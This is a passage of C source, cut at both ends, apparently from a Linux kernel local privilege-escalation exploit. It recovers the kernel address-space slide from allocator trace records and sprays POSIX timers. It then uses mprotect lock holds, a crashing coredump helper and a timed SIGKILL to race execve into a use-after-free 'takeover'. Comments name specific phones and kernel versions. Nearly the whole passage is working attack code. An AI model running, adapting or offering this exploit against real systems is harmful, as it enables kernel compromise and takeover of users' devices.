    /* The calibration timers were created by this (logger) thread; read the
     * CPU(s) it actually ran on across the loop. */
    n = read_cpu(d0, raw, 24u << 20);
    if (d1 != d0)
    {
        size_t off = n > 0 ? (size_t)n : 0;
        long n2 = read_cpu(d1, raw + off, (32u << 20) - off);

        if (n2 > 0)
            n += n2;
    }
    if (n <= 0)
    {
        logf("[base] trace empty n=%ld d0=%d d1=%d made=%d\n",
             n, d0, d1, made);
        return 0;
    }

    {
        c = scan_timer_allocs(raw, (size_t)n, me, ptrs, 512, NULL);
        /*
         * The strict low21 filter above assumes a 2 MiB-aligned boot slide.
         * On a physically misaligned Image load (arm64 folds the load
         * misalignment into the slide) it finds nothing: identify the timer
         * records by pid + object size instead, pick the site by multiplicity
         * and adopt its slide.  Fail closed when no site clearly wins.
         */
        if (c == 0 && STATIC_TIMER_SITE)
        {
            struct timer_slide_bucket buckets[TIMER_SLIDE_MAX_BUCKETS];
            unsigned long long slide = 0;
            int nb = 0, nvalid = 0, overflow = 0, win = 0, second = 0;
            enum timer_slide_result sr;

            nvalid = scan_slide_candidates(raw, (size_t)n, me, buckets,
                                           TIMER_SLIDE_MAX_BUCKETS, &nb,
                                           &overflow);
            sr = timer_slide_pick(STATIC_TIMER_SITE, made, buckets, nb,
                                  overflow, &slide, &win, &second);
            if (sr == TIMER_SLIDE_OK)
            {
                g_slide = slide;
                g_slide_low21 = slide & TIMER_MATCH_MASK;
                logf("[base] slide boot=%#llx low21=%#llx site=%#llx "
                     "count=%d second=%d candidates=%d made=%d\n",
                     slide, g_slide_low21, STATIC_TIMER_SITE + slide, win,
                     second, nvalid, made);
                c = scan_timer_allocs(raw, (size_t)n, me, ptrs, 512, NULL);
            }
            else
            {
                logf("[base] slide bootstrap failed: reason=%s buckets=%d "
                     "candidates=%d made=%d\n",
                     timer_slide_result_name(sr), nb, nvalid, made);
                for (int k = 0; k < nb; k++)
                    logf("[base] slide bucket[%d] site=%#llx count=%d\n",
                         k, buckets[k].site, buckets[k].count);
            }
        }

        for (size_t i = 16; i + 12 <= (size_t)n; i += 4)
        {
            unsigned long long pfn = u64(raw, i);

            if (pfn >= (1ULL << 26) || (int)u32(raw, i + 8) != 1 ||
                u32(raw, i - 4) != (unsigned)me ||
                (u32(raw, i - 8) & 0xffff) != g_t_page_alloc)
                continue;
            if (rn == 64)
                memmove(recent, recent + 1, 63 * sizeof(recent[0])), rn--;
            recent[rn++] = pfn;
        }
        for (int i = 0; i < c; i++)
        {
            unsigned long long slab = ptrs[i] & ~0x1fffULL;

            for (int j = 0; j < rn; j++)
            {
                unsigned long long base = slab - (recent[j] << 12);
                int f = 0;

                for (int k = 0; k < hc; k++)
                    if (hist[k] == base)
                    {
                        hcnt[k]++;
                        f = 1;
                        break;
                    }
                if (!f && hc < 64)
                {
                    hist[hc] = base;
                    hcnt[hc] = 1;
                    hc++;
                }
            }
        }
    }
    if (c == 0)
    {
        unsigned id = 0, ka_id = 0, pa_id = 0, pf_id = 0;
        int ka = read_event_id("kmem_cache_alloc", &id);

        if (ka == 0)
            ka_id = id;
        id = 0;
        int pa = read_event_id("mm_page_alloc", &id);

        if (pa == 0)
            pa_id = id;
        id = 0;
        int pf = read_event_id("mm_page_free", &id);

        if (pf == 0)
            pf_id = id;
        log_calibration_records(raw, (size_t)n, me, n, d0, d1, made);
        logf("[base] diag ids kmem_cache_alloc=%u(%d) mm_page_alloc=%u(%d) "
             "mm_page_free=%u(%d)\n",
             ka_id, ka, pa_id, pa, pf_id, pf);
        log_trace_file("kmem_cache_alloc.enable",
                       "events/kmem/kmem_cache_alloc/enable");
        log_trace_file("kmem_cache_alloc.filter",
                       "events/kmem/kmem_cache_alloc/filter");
        log_trace_file("mm_page_alloc.enable",
                       "events/kmem/mm_page_alloc/enable");
        log_trace_file("rss_stat.trigger",
                       "events/kmem/rss_stat/trigger");
    }
    {
        unsigned long long best = 0, bestc = 0;

        for (int k = 0; k < hc; k++)
            if (hcnt[k] > bestc)
            {
                bestc = hcnt[k];
                best = hist[k];
            }
        logf("[base] made=%d slab_recs=%d pfns=%d best=%#llx count=%llu\n",
             made, c, rn, best, bestc);
        return bestc >= 4 ? best : 0;
    }
}

static void kick_rss(void)
{
    size_t n = (size_t)32 << 20;
    char *p = mmap(NULL, n, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

    if (p == MAP_FAILED)
        return;
    for (size_t i = 0; i < n; i += PAGE)
        p[i] = 1;
    munmap(p, n);
}

static timer_t *g_prefill;

static void prefill_timers(int n)
{
    struct sigevent ev;

    g_prefill = calloc((size_t)n, sizeof(*g_prefill));
    if (!g_prefill)
        return;
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (int i = 0; i < n; i++)
    {
        if (timer_create(CLOCK_MONOTONIC, &ev, &g_prefill[i]))
            break;
    }
}

static int prepare_fragmented_range(void)
{
    size_t len = (size_t)g_vma_count * PAGE;
    int fd = (int)syscall(SYS_memfd_create, "vma-page", 1);
    void *base;
    if (fd < 0 || ftruncate(fd, PAGE))
        return -1;
    base = mmap(NULL, len, PROT_NONE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (base == MAP_FAILED)
        return -1;
    for (unsigned long i = 0; i < g_vma_count; i++)
    {
        void *want = (char *)base + i * PAGE;
        if (mmap(want, PAGE, PROT_READ, MAP_SHARED | MAP_FIXED, fd, 0) != want)
            return -1;
    }
    close(fd);
    g_frag_base = base;
    g_frag_len = len;
    return 0;
}

/* One gate count: mapped PROT_READ, mprotected PROT_NONE at the rendezvous.
 * A change of protection, so the walk is not a no-op. */
static int try_gate_range(unsigned pages)
{
    size_t len = (size_t)pages * PAGE;
    int fd = (int)syscall(SYS_memfd_create, "gate-page", 1);
    void *base;

    if (fd < 0)
        return -1;
    if (ftruncate(fd, PAGE))
    {
        close(fd);
        return -1;
    }
    base = mmap(NULL, len, PROT_NONE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (base == MAP_FAILED)
    {
        close(fd);
        return -1;
    }
    for (unsigned long i = 0; i < pages; i++)
    {
        void *want = (char *)base + i * PAGE;

        if (mmap(want, PAGE, PROT_READ, MAP_SHARED | MAP_FIXED, fd, 0) != want)
        {
            close(fd);
            munmap(base, len);
            return -1;
        }
    }
    close(fd);
    g_gate_base = base;
    g_gate_len = len;
    g_gate_vmas_used = pages;
    return 0;
}

/* The gate's own fragmented range.  The tool cannot read vm.max_map_count, so
 * a count the device refuses degrades instead of failing the plant. */
static int prepare_gate_range(void)
{
    unsigned n = g_gate_vmas;

    for (;;)
    {
        if (!try_gate_range(n))
            return 0;
        if (n <= GATE_VMAS_FLOOR)
            break;
        n /= 2;
        if (n < GATE_VMAS_FLOOR)
            n = GATE_VMAS_FLOOR;
    }
    return -1;
}

/* The ordered release's second hold (docs/analysis/timer-h1-arm-plan.md).
 * Its issuer is the arm's business: in d mode locker slot 0 calls it after
 * the parent's 'D' arm; in h1 mode the gate thread calls it on its own
 * first-hold return, so the request needs no cross-thread wake.  The stamp
 * is the latest observable point before the syscall: the mprotect does not
 * return until it owns the lock, so there is no userspace "queued" signal. */
static void second_hold(void)
{
    struct timespec a, b;
    long us;
    unsigned my_gen = atomic_load(&g_my_gen);

    if (!plant_gen_ok(my_gen))
        return;
    if (g_stage_page)
    {
        atomic_store(&g_stage_page->arm_stamped, 1);
        atomic_store(&g_stage_page->t_h2_arm, now_ns());
    }
    clock_gettime(CLOCK_MONOTONIC, &a);
    (void)syscall(SYS_mprotect, g_gate_base, g_gate_len, PROT_READ);
    clock_gettime(CLOCK_MONOTONIC, &b);
    us = (long)(b.tv_sec - a.tv_sec) * 1000000 +
         (b.tv_nsec - a.tv_nsec) / 1000;
    if (g_stage_page && plant_gen_ok(my_gen))
    {
        atomic_store(&g_stage_page->h2_hold_us, (unsigned long long)us);
        atomic_store(&g_stage_page->t_h2_end, now_ns());
    }
}

static int locker_fn(void *x)
{
    int prot = PROT_NONE;
    unsigned slot = (unsigned)(uintptr_t)x;
    unsigned my_gen = atomic_load(&g_my_gen);
    {
        int lc = pin_at(pinning_find(&g_layout, "locker"),
                        g_cpus.locker[slot % (unsigned)g_cpus.n_locker],
                        "locker");

        if (lc < 0)
        {
            lc = g_cpus.log;
            if (pin_cpu(lc, "locker"))
                target_layout_err("[-] layout: locker pin failed\n");
            logf("[!] layout: locker sharing the logger cpu%d\n", lc);
            (void)pinning_pin(&g_layout, &g_status,
                              pinning_find(&g_layout, "locker"), lc);
        }
    }
    {
        unsigned long long deadline = now_ns() + (HELPER_WAIT_MS * 1000000ull);

        while (!atomic_load(&g_go) && plant_gen_ok(my_gen))
        {
            if (now_ns() > deadline)
            {
                logf("[!] locker: go timeout; exiting\n");
                _exit(0);
            }
            sched_yield();
        }
        if (!plant_gen_ok(my_gen))
            _exit(0);
    }
    atomic_fetch_add(&g_locker_started, 1);
    if (g_order)
    {
        /* Ordered release: slot 0 is the second gate in d mode only; the
         * other slots idle (their contention would only delay the leader's
         * read at the first hold's release).  The d arm requests its hold on
         * the parent's 'D' observation, while the first hold still owns the
         * lock, so the request queues behind the first hold and behind the
         * leader's read.  At the first hold's release the readers are granted
         * and this hold is handed the lock next; the crash's coredump write,
         * released on the same observation, queues behind it.  A request
         * issued after the first hold's return (the previous core_state
         * shape) could reach the lock after the crash's write took the free
         * window (validation 2026-12-10).  The h1 arm does not use this slot:
         * its trigger is the gate's own return, so the gate thread issues
         * the second hold itself (docs/analysis/timer-h1-arm-plan.md). */
        if (slot == 0 && g_arm_mode == TIMER_ARM_D)
        {
            unsigned long long deadline =
                now_ns() + (HELPER_WAIT_MS * 1000000ull);

            while (!atomic_load(&g_stage_page->h2_go))
            {
                /* A failed plant's killer stops its helpers; a lingering
                 * waiter would act on the next plant's shared stamps. */
                if (atomic_load(&g_stop) || !plant_gen_ok(my_gen))
                    _exit(0);
                if (now_ns() > deadline)
                {
                    if (plant_gen_ok(my_gen))
                        atomic_store(&g_stage_page->sched_err,
                                     SCHED_ERR_NO_D);
                    atomic_store(&g_stop, 1);
                    _exit(0);
                }
                sched_yield();
            }
            second_hold();
        }
        while (!atomic_load(&g_stop) && plant_gen_ok(my_gen))
            sched_yield();
        _exit(0);
    }
    while (!atomic_load(&g_stop) && plant_gen_ok(my_gen))
    {
        unsigned hslot = slot % (unsigned)LOCKERS;
        unsigned long long in = now_ns();

        /* In-window stamp: a vDSO clock read and an atomic store, no
         * syscall and no log (see struct plant_stage).  The stores bracket
         * the mprotect that holds the mmap write lock. */
        if (g_stage_page)
            atomic_store(&g_stage_page->hold[hslot].in, in);
        syscall(SYS_mprotect, g_frag_base, g_frag_len, prot);
        if (g_stage_page && plant_gen_ok(my_gen))
        {
            atomic_store(&g_stage_page->hold[hslot].out, now_ns());
            atomic_fetch_add(&g_stage_page->hold[hslot].n, 1);
        }
        prot = prot == PROT_NONE ? PROT_READ : PROT_NONE;
    }
    _exit(0);
}
static int gate_fn(void *x)
{
    (void)x;
    unsigned my_gen = atomic_load(&g_my_gen);
    {
        int gc = pin_request(pinning_find(&g_layout, "gate"), "gate");

        if (gc < 0)
            target_layout_err("[-] layout: gate pin failed (%s)\n",
                              cpu_alloc_status_name(gc));
        logf("[cpu] gate landed cpu%d\n", gc);
    }
    while (!atomic_load(&g_gate_go) && plant_gen_ok(my_gen))
        sched_yield();
    if (!plant_gen_ok(my_gen))
        _exit(0);
    {
        struct timespec a, b;
        long us;

        long rc;

        clock_gettime(CLOCK_MONOTONIC, &a);
        atomic_store(&g_gate_in, 1);
        rc = syscall(SYS_mprotect, g_gate_base, g_gate_len, PROT_NONE);
        clock_gettime(CLOCK_MONOTONIC, &b);
        us = (long)(b.tv_sec - a.tv_sec) * 1000000 +
             (b.tv_nsec - a.tv_nsec) / 1000;
        /* No log here: this is the release instant of the rendezvous (the
         * parent reports the hold after the reap).  TIMER_GATE_DIAG restores
         * an in-window line for a diagnostic run only (it is a syscall in the
         * remaining window and costs the landing, like TIMER_CRASH_LOG). */
        atomic_store(&g_gate_hold_us, (int)us);
        if (g_stage_page && plant_gen_ok(my_gen))
        {
            atomic_store(&g_stage_page->gate_hold_us, (unsigned long long)us);
            atomic_store(&g_stage_page->gate_vmas, g_gate_vmas_used);
            atomic_store(&g_stage_page->t_h1_end, now_ns());
        }
        if (getenv("TIMER_GATE_DIAG"))
            logf("[+] gate diag: rc=%ld errno=%d hold=%ldus\n", rc, errno,
                 us);
    }
    /* h1 arm: this gate's own return is the trigger, so it issues the second
     * hold itself — no locker wake, no cross-thread latency.  The request
     * lands after the release, so the leader's read is granted (or already
     * done) and this hold is granted at or after the read's release; its walk
     * must outlast the exit lever (docs/analysis/timer-h1-arm-plan.md). */
    if (g_order && g_arm_mode == TIMER_ARM_H1)
        second_hold();
    if (!g_order)
    {
        while (!atomic_load(&g_stop) && plant_gen_ok(my_gen))
            sched_yield();
        _exit(0);
    }
    /*
     * Ordered release, P2: this gate takes the first hold only.  The second
     * hold is requested by locker slot 0 the moment the parent sees the leader
     * blocked ('D'), while this hold still owns the write lock: the request
     * queues *behind this hold and behind the leader's read*, so at this
     * hold's release the readers (the leader's read and the crash's fault
     * handler, released on the same observation) are granted first and the
     * second hold is handed the lock next.  The crash's coredump write then
     * queues behind the second hold, and its release -- tens of ms later, past
     * Z -- grants the crash first.  Requesting the second hold after this
     * return instead (the previous core_state shape) raced the crash's write
     * into the free window at the leader's read release (validation
     * 2026-12-10).  The killable h1 arm does request it on this return, and
     * this gate issues it itself (above): its kill is not an mm writer, so
     * the core_state race does not apply, but the second hold's walk must
     * outlast the exit lever (timer-h1-arm-plan.md).
     */
    while (!atomic_load(&g_stop) && plant_gen_ok(my_gen))
        sched_yield();
    _exit(0);
}
static int sentinel_fn(void *x)
{
    (void)x;
    prctl(PR_SET_NAME, "ysentinel", 0, 0, 0);
    {
        int sc = pin_request(pinning_find(&g_layout, "sentinel"),
                             "sentinel");

        if (sc < 0)
            (void)pin_cpu(g_cpus.log, "sentinel");
    }
    for (;;)
        pause();
    return 0;
}
static int killer_fn(void *x)
{
    int tid, tgid;
    unsigned my_gen = atomic_load(&g_my_gen);
    (void)x;
    if (pin_request(pinning_find(&g_layout, "victim"), "killer") < 0)
        _exit(127);
    {
        unsigned long long deadline = now_ns() + (HELPER_WAIT_MS * 1000000ull);

        while (!(tid = atomic_load(&g_exec_tid)))
        {
            if (!plant_gen_ok(my_gen))
                _exit(0);
            if (now_ns() > deadline)
            {
                logf("[!] killer: exec tid timeout; exiting\n");
                if (g_stage_page && plant_gen_ok(my_gen))
                    atomic_store(&g_stage_page->kill_reason,
                                 TIMER_KILL_TID_TIMEOUT);
                atomic_store(&g_stop, 1); /* stop the plant's helpers */
                _exit(0);
            }
            sched_yield();
        }
    }
    tgid = atomic_load(&g_target_tgid);
    {
        unsigned long long deadline = now_ns() + (HELPER_WAIT_MS * 1000000ull);

        for (;;)
        {
            long r = syscall(SYS_tgkill, tgid, tid, 0);

            if (!plant_gen_ok(my_gen))
                _exit(0);
            if (r < 0 && errno == ESRCH)
                break;
            if (now_ns() > deadline)
            {
                logf("[!] killer: exec tid never vanished; exiting\n");
                if (g_stage_page && plant_gen_ok(my_gen))
                    atomic_store(&g_stage_page->kill_reason,
                                 TIMER_KILL_TID_NEVER_VANISHED);
                atomic_store(&g_stop, 1); /* stop the plant's helpers */
                _exit(0);
            }
            sched_yield();
        }
    }
    /*
     * Ordered release: never kill blind.  The kill is released only after
     * the second hold's request is stamped (the parent's 'D' arm); the arm
     * precedes the tid vanish by construction, so a missing stamp means the
     * observation failed and the plant must retry without the group kill.
     * The bounded spin covers the slot-0 gate being scheduled late; 50 ms is
     * far inside the first hold's remaining time and the plant's retry
     * budget, and the normal case exits on the first read.
     */
    if (g_order)
    {
        unsigned long long deadline = now_ns() + ARM_WAIT_NS;
        int armed = 0;

        while (g_stage_page && !atomic_load(&g_stage_page->t_h2_arm))
        {
            if (!plant_gen_ok(my_gen))
                _exit(0);
            if (now_ns() > deadline)
                break;
            sched_yield();
        }
        if (g_stage_page && atomic_load(&g_stage_page->t_h2_arm))
            armed = 1;
        if (!armed)
        {
            logf("[-] killer: second hold not armed; no kill\n");
            if (g_stage_page && plant_gen_ok(my_gen))
                atomic_store(&g_stage_page->kill_reason, TIMER_KILL_NO_ARM);
            atomic_store(&g_stop, 1); /* stop the plant's helpers */
            _exit(0);
        }
        /* h1 mode: the second hold is only in front of the exec read if the
         * exec entered inside the first hold.  t4 after h1 means the gate
         * had already released and the read may find a free lock; fail
         * closed rather than kill blind. */
        if (g_arm_mode == TIMER_ARM_H1 && g_stage_page)
        {
            unsigned long long t4 = atomic_load(&g_stage_page->t[4]);
            unsigned long long h1 = atomic_load(&g_stage_page->t_h1_end);

            if (!t4 || !h1 || t4 >= h1)
            {
                logf("[-] killer: exec not inside the first hold "
                     "(t4=%llu h1=%llu); no kill\n", t4, h1);
                atomic_store(&g_stage_page->kill_reason,
                             TIMER_KILL_T4_AFTER_H1);
                atomic_store(&g_stop, 1); /* stop the plant's helpers */
                _exit(0);
            }
        }
        /* d mode: the second hold's request must have been issued while the
         * first hold still owned the lock (timer-core-state-d-hardening-plan
         * §4), and the observer must have proven the slot-0 writer queued
         * behind the leader's read (§13).  The first-hold return stamp is
         * written by the gate thread after its mprotect returns, so wait for
         * it (bounded) rather than accepting a pending store, and require the
         * observer's queue-entry record (or fail closed). */
        if (g_arm_mode == TIMER_ARM_D && g_stage_page)
        {
            unsigned long long arm = atomic_load(&g_stage_page->t_h2_arm);
            unsigned long long h1 = atomic_load(&g_stage_page->t_h1_end);
            unsigned long long q = 0;
            unsigned long long t1;

            t1 = now_ns();
            while (!h1 && now_ns() - t1 < ARM_WAIT_NS)
            {
                if (!plant_gen_ok(my_gen))
                    _exit(0);
                h1 = atomic_load(&g_stage_page->t_h1_end);
            }
            if (!h1 || h1 < arm)
            {
                logf("[-] killer: d arm late or unstamped (arm=%llu h1=%llu); "
                     "no kill\n", arm, h1);
                if (plant_gen_ok(my_gen))
                    atomic_store(&g_stage_page->kill_reason,
                                 TIMER_KILL_NO_ARM);
                atomic_store(&g_stop, 1); /* stop the plant's helpers */
                _exit(0);
            }
            t1 = now_ns();
            while (!(q = atomic_load(&g_stage_page->t_h2_queued)) &&
                   !atomic_load(&g_stage_page->sched_err) &&
                   now_ns() - t1 < ARM_WAIT_NS)
            {
                if (!plant_gen_ok(my_gen))
                    _exit(0);
                sched_yield();
            }
            if (!q || atomic_load(&g_stage_page->sched_err))
            {
                logf("[-] killer: second hold not proven queued "
                     "(q=%llu serr=%d); no kill\n", q,
                     atomic_load(&g_stage_page->sched_err));
                if (plant_gen_ok(my_gen))
                    atomic_store(&g_stage_page->kill_reason,
                                 TIMER_KILL_NO_ARM);
                atomic_store(&g_stop, 1); /* stop the plant's helpers */
                _exit(0);
            }
        }
    }
    if (!plant_gen_ok(my_gen))
        _exit(0);
    /* The old exec tid vanished: from here to t_kill is the killer's own
     * dispatch, not the old leader's exit wait. */
    if (g_stage_page)
        atomic_store(&g_stage_page->t_tid_gone, now_ns());
    if (g_stage_page)
    {
        atomic_store(&g_stage_page->kill_reason, TIMER_KILLED);
        atomic_store(&g_stage_page->t_kill, now_ns());
    }
    {
        long kr = syscall(SYS_tgkill, tgid, tgid, SIGKILL);

        if (g_stage_page)
        {
            atomic_store(&g_stage_page->kill_ret, (int)kr);
            atomic_store(&g_stage_page->kill_errno, kr < 0 ? errno : 0);
        }
    }
    atomic_store(&g_stop, 1);
    _exit(0);
}
/*
 * The 5.10 trigger: a separate process sharing the target's mm that crashes
 * with a bounded core dump.  Armed by the exec thread immediately before its
 * execve so the coredump's mmap write lock queues ahead of exec_mmap's read
 * lock; 5.10's zap_threads then sets old_mm->core_state while the exec waits.
 * The dump's file is the cwd's `core` (core_pattern = core here).
 */
static int crasher_fn(void *x)
{
    (void)x;
    unsigned my_gen = atomic_load(&g_my_gen);
    /* Named so the parent can find the dumper to kill (TIMER_KILL_DUMP). */
    prctl(PR_SET_NAME, "ycrasher", 0, 0, 0);
    /* The rendezvous gate wants the crash to happen while the exec is still
     * inside de_thread: run the crasher on its own CPU so it does not have to
     * wait for the exec thread's slot on the victim CPU.  It parks on the
     * gate's write lock before its zap, so the concurrent crash is safe. */
    {
        int cc;

        if (!g_gate_env)
        {
            /* The gate-off diagnostic keeps the original crash-first shape:
             * the crasher rides the victim's CPU (no plan request). */
            cc = g_cpus.victim;
            if (pin_cpu(cc, "crasher"))
                target_layout_err("[-] layout: crasher pin failed\n");
        }
        else
        {
            cc = pin_request(pinning_find(&g_layout, "crash"), "crasher");
            if (cc < 0)
                target_layout_err("[-] layout: crasher pin failed (%s)\n",
                                  cpu_alloc_status_name(cc));
        }
        logf("[cpu] crasher landed cpu%d\n", cc);
        atomic_store(&g_crasher_cpu, cc);
    }
    /* Both are setup, not part of the crash: do them before the release.
     * After the release the only thing this thread may do is fault (the R3b.10
     * window rule). */
    {
        struct rlimit rl = {CORE_LIMIT, CORE_LIMIT};

        (void)setrlimit(RLIMIT_CORE, &rl);
    }
    prctl(PR_SET_DUMPABLE, 1, 0, 0, 0);
    if (g_order)
    {
        /* Ordered release, P3: the crash is a kill-delivered SIGSEGV, not a
         * page fault.  The parent sends it after the second gate has queued
         * its hold (both behind the first hold), so this thread's coredump
         * write is a pure writer queued behind the second hold -- there is no
         * page-fault handler read to contend with the leader's read or to
         * synchronise the write with the readers' release (validation
         * 2026-12-10: a fault-driven crash either blocked on the second hold
         * or stole the free window at the leader's read release).  sched_yield
         * keeps this thread in and out of the kernel so the signal is
         * delivered promptly; the process dies in do_coredump. */
        unsigned long long deadline = now_ns() + (HELPER_WAIT_MS * 1000000ull);

        while (now_ns() < deadline && plant_gen_ok(my_gen))
        {
            sched_yield();
        }
        _exit(0);
    }
    else
    {
        while (!atomic_load(&g_crash_now) && plant_gen_ok(my_gen))
            sched_yield();
    }
    /* The log must not add syscalls here: the crash has to beat de_thread's
     * zap of the thread group (see the R3 trigger record).  The layout line
     * carries the victim CPU this thread shares with the exec thread.
     * TIMER_CRASH_LOG=1 restores the line for diagnostics, at the measured
     * cost of the landing (R3b.10). */
    if (getenv("TIMER_CRASH_LOG"))
        logf("[+] crasher: armed, crashing for the core_state window\n");
    /* Userspace handshake (no syscall): the old tool's exec waited for this
     * before its execve.  The ordered schedule does not wait; the stamps are
     * the release and fault instants the checker compares with the holds. */
    if (g_stage_page)
        atomic_store(&g_stage_page->t_crash_flag, now_ns());
    atomic_store(&g_crashing, 1);
    if (g_stage_page)
        atomic_store(&g_stage_page->t_crash_fault, now_ns());
    *(volatile int *)0 = 1;
    return 0;
}

static int spawn_vm_helper_arg(int (*fn)(void *), void *arg)
{
    void *st = mmap(NULL, HELPER_STACK, PROT_READ | PROT_WRITE,
                    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (st == MAP_FAILED)
        return -1;
    int p = clone(fn, (char *)st + HELPER_STACK, CLONE_VM | SIGCHLD, arg);
    if (p < 0)
        munmap(st, HELPER_STACK);
    return p;
}

static int spawn_vm_helper(int (*fn)(void *))
{
    return spawn_vm_helper_arg(fn, NULL);
}

/* One plant's teardown: the target's process group holds every helper
 * (spawn_vm_helper children inherit T's pgid; setpgid is done by both T and
 * the parent right after fork).  Kill the group so a failed or aborted plant
 * leaves no gate/locker/crasher helper spinning on the shared page. */
static void plant_kill_group(pid_t t)
{
    (void)kill(-t, SIGKILL);
    (void)kill(t, SIGKILL);
}

/* The takeover's execve arguments.  Static arrays keep the addresses stable:
 * exec_prefault() touches these same pages before the gate is armed
 * (timer-core-state-d-hardening-plan §14). */
static const char g_exec_path[] = "/proc/self/exe";
static const char g_exec_arg0[] = "";
static volatile char g_prefault_sink;

static void prefault_byte(const char *p)
{
    g_prefault_sink = *(volatile const char *)p;
}

/* Make every user page the takeover's post-gate path touches resident before
 * the gate's first hold starts.  On 5.15 the gate's mprotect holds
 * mmap_write_lock (and mm->mmap_seq odd) for the whole walk, so a user page
 * fault taken in the window aborts speculative fault handling and sleeps on
 * mmap_read_lock until the hold releases: de_thread() never runs before h1
 * and the old leader never queues (HONOR 400 5.15.194, S2).  With the PTEs
 * already in the child's mm no fault is taken in the window.  All touches are
 * plain memory accesses before g_gate_go releases the gate; no syscall is
 * added to the window. */
static void exec_prefault(void)
{
    prefault_byte(&g_exec_path[0]);
    prefault_byte(&g_exec_path[sizeof g_exec_path - 2]);
    prefault_byte(&g_exec_arg0[0]);
    if (g_stage_page)
        atomic_store(&g_stage_page->err, 0u); /* a writable PTE for stage_mark */
    (void)now_ns(); /* clock_gettime/vDSO pages used by stage_mark */
}

static void *exec_thread(void *x)
{
    struct sigevent ev_none, ev_victim;
    struct itimerspec dormant;
    char b = 'R', ack;
    char *const argv[] = {(char *)g_exec_arg0, NULL};
    char *const envp[] = {NULL};
    (void)x;
    g_exec_cpu = pin_request(pinning_find(&g_layout, "victim"), "exec");
    if (g_exec_cpu < 0)
        _exit(119);
    prctl(PR_SET_NAME, "yexec", 0, 0, 0);
    memset(&ev_none, 0, sizeof(ev_none));
    ev_none.sigev_notify = SIGEV_NONE;
    memset(&ev_victim, 0, sizeof(ev_victim));
    ev_victim.sigev_notify = SIGEV_SIGNAL;
    ev_victim.sigev_signo = SIGRTMIN;
    memset(&dormant, 0, sizeof(dormant));
    dormant.it_value.tv_sec = 3600;

    if (write(g_ready_w, &b, 1) != 1)
        _exit(117);
    if (read(g_ack_r, &ack, 1) != 1)
        _exit(118);
    /* Killable timeline: 1 ack, 2 timers done, 3 lockers started.  Core_state
     * keeps the gate meanings for the same slots. */
    if (TRIGGER != TRIGGER_CORE_STATE)
        stage_mark(1);

    for (int i = 0; i < NTIMERS; i++)
    {
        timer_t t;
        struct sigevent *e = (i == VICTIM_IDX) ? &ev_victim : &ev_none;
        if (timer_create(CLOCK_THREAD_CPUTIME_ID, e, &t))
            _exit(120);
        if (i == VICTIM_IDX && timer_settime(t, 0, &dormant, NULL))
            _exit(121);
    }
    if (TRIGGER != TRIGGER_CORE_STATE)
        stage_mark(2);
    {
        struct plant_ids ids;

        ids.tid = (int)syscall(SYS_gettid);
        ids.crasher = atomic_load(&g_crasher_pid);
        ids.sentinel = atomic_load(&g_sentinel_pid);
        ids.cpu = g_exec_cpu;
        ids.crasher_cpu = atomic_load(&g_crasher_cpu);
        ids.locker0 = atomic_load(&g_locker0_pid);
        atomic_store(&g_exec_tid, ids.tid);
        if (write(g_tid_w, &ids, sizeof(ids)) != sizeof(ids))
            _exit(122);
    }
    /* Keep the target paused until the parent has captured V and armed the
     * spray; the free still has not happened at this point. */
    if (g_timer_go_r >= 0)
    {
        char tgo;

        if (read(g_timer_go_r, &tgo, 1) != 1)
            _exit(124);
    }
    atomic_store(&g_go, 1);
    while (atomic_load(&g_locker_started) < LOCKERS &&
           !atomic_load(&g_layout_err))
        sched_yield();
    if (atomic_load(&g_layout_err))
        _exit(119);
    /* Killable: the lockers are in their mprotect loop from here. */
    if (TRIGGER != TRIGGER_CORE_STATE)
        stage_mark(3);
    for (volatile unsigned long i = 0; i < 5000000UL; i++)
        __asm__ volatile("" ::: "memory");
    /* The pages the post-gate path touches are resident before the gate is
     * released (timer-core-state-d-hardening-plan §14). */
    exec_prefault();
    if (TRIGGER != TRIGGER_CORE_STATE && g_order)
    {
        /* Ordered release, killable P1: arm the gate's first hold and wait
         * until its mprotect has begun.  The hold is what keeps the old
         * leader's exit_mm read queued at de_thread; the parent's 'D'
         * observation then requests the second hold (locker slot 0), behind
         * which this thread's exec_mmap read queues. */
        atomic_store(&g_gate_go, 1);
        while (!atomic_load(&g_gate_in) && !atomic_load(&g_layout_err))
            sched_yield();
        if (atomic_load(&g_layout_err))
            _exit(119);
    }
    if (TRIGGER == TRIGGER_CORE_STATE)
    {
        if (g_order)
        {
            /*
             * Ordered release, P0: enter the handover as soon as the gate's
             * first hold is requested.  The crash is no longer waited for --
             * it is released later by the gate, behind the second hold, with
             * the takeover already inside de_thread.  The parent observes the
             * old main thread blocked on the first hold and arms the second;
             * from here to exec_mmap's check only the dance's own syscall is
             * allowed (the window rule).
             */
            atomic_store(&g_gate_go, 1);
            while (!atomic_load(&g_gate_in) && !atomic_load(&g_layout_err))
                sched_yield();
            if (atomic_load(&g_layout_err))
                _exit(119);
            stage_mark(1);
        }
        else
        {
            /* The old single-hold shape: the gate-off diagnostic, or a plant
             * that could not map the shared page.  Kept as the A/B reference;
             * the ordered schedule above is the product path. */
            if (g_gate_env)
            {
                atomic_store(&g_gate_go, 1);
                while (!atomic_load(&g_gate_in) &&
                       !atomic_load(&g_layout_err))
                    sched_yield();
                if (atomic_load(&g_layout_err))
                    _exit(119);
                stage_mark(1);
                for (volatile unsigned long i = 0; i < 50000UL; i++)
                    __asm__ volatile("" ::: "memory");
            }
            /* The window rule: from here to exec_mmap's check only the
             * dance's own syscall is allowed.  The gate holds the mmap write
             * lock across the crash, the crasher's coredump_wait queues as a
             * writer on it, and this thread's de_thread() + exec_mmap read
             * lock queue behind; the release order is enforced by the rwsem,
             * not by polling the crasher's state (that poll was
             * open/read/close + logf in the window and is gone). */
            atomic_store(&g_crash_now, 1);
            stage_mark(2);
            if (g_gate_env)
            {
                /* Event-ordered head start: wait for the crasher to publish
                 * that it is scheduled and about to fault.  The wait is a
                 * userspace load loop (no syscall, the window rule); the
                 * bound keeps a starved crasher from hanging the plant.  The
                 * short spin after the flag covers the crasher's
                 * store-to-fault preemption. */
                volatile unsigned long i = 0;

                while (!atomic_load(&g_crashing) && i < g_crash_wait)
                    i++;
                {
                    unsigned long long t3 = now_ns();

                    if (g_stage_page)
                    {
                        atomic_store(&g_stage_page->timeout,
